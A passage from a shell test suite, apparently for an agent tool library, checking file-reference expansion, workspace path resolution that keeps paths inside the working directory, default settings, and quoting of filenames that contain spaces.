    mkdir -p "$LODGE_DIR"
    echo "lodge content" > "$LODGE_DIR/notes.md"
    result=$(tools_expand_file_refs "$LODGE_DIR/notes.md" "/some/other/workdir")
    assert_contains "$result" "lodge content"
    LODGE_DIR="$_saved_lodge_dir"
    _teardown_tools
  }

# ── tools_expand_file_refs — workspace path resolution ─────────
describe "tools_expand_file_refs — /write-style workspace resolution"

  it "strips leading / and resolves relative to workdir" && { _setup_tools; mkdir -p "$TMPDIR_TOOLS/responses"; echo "workspace file" > "$TMPDIR_TOOLS/responses/out.md"; result=$(tools_expand_file_refs "/responses/out.md" "$TMPDIR_TOOLS"); assert_contains "$result" "workspace file"; _teardown_tools; }

  it "does not resolve absolute path outside workdir" && { result=$(tools_expand_file_refs "/nonexistent/abs/path/file.txt" "/tmp"); assert_contains "$result" "/nonexistent/abs/path/file.txt"; assert_not_contains "$result" "truncated"; }

# ── tools_expand_file_refs — AGENT_FILE_EXPAND toggle ──────────
describe "tools_expand_file_refs — AGENT_FILE_EXPAND toggle"

  it "file expand is enabled by default" && assert_eq "${AGENT_FILE_EXPAND:-1}" "1"
  it "AGENT_FILE_EXPAND_CHARS defaults to 1000" && assert_eq "${AGENT_FILE_EXPAND_CHARS:-1000}" "1000"

# ── tools_quote_filename_spaces ────────────────────────────────
describe "tools_quote_filename_spaces"

  it "quotes space-separated filenames ending in known extension" && { input="report investment advice on United Healthgroup.md some content here"; expected="\"report investment advice on United Healthgroup.md\" some content here"; result=$(tools_quote_filename_spaces "$input"); assert_eq "$result" "$expected"; }

  it "does not quote single word filenames with extension" && { input="report.md some content here"; result=$(tools_quote_filename_spaces "$input"); assert_eq "$result" "$input"; }

  it "does not quote already quoted filenames" && { input="\"my report.md\" some content here"; result=$(tools_quote_filename_spaces "$input"); assert_eq "$result" "$input"; }

test_end

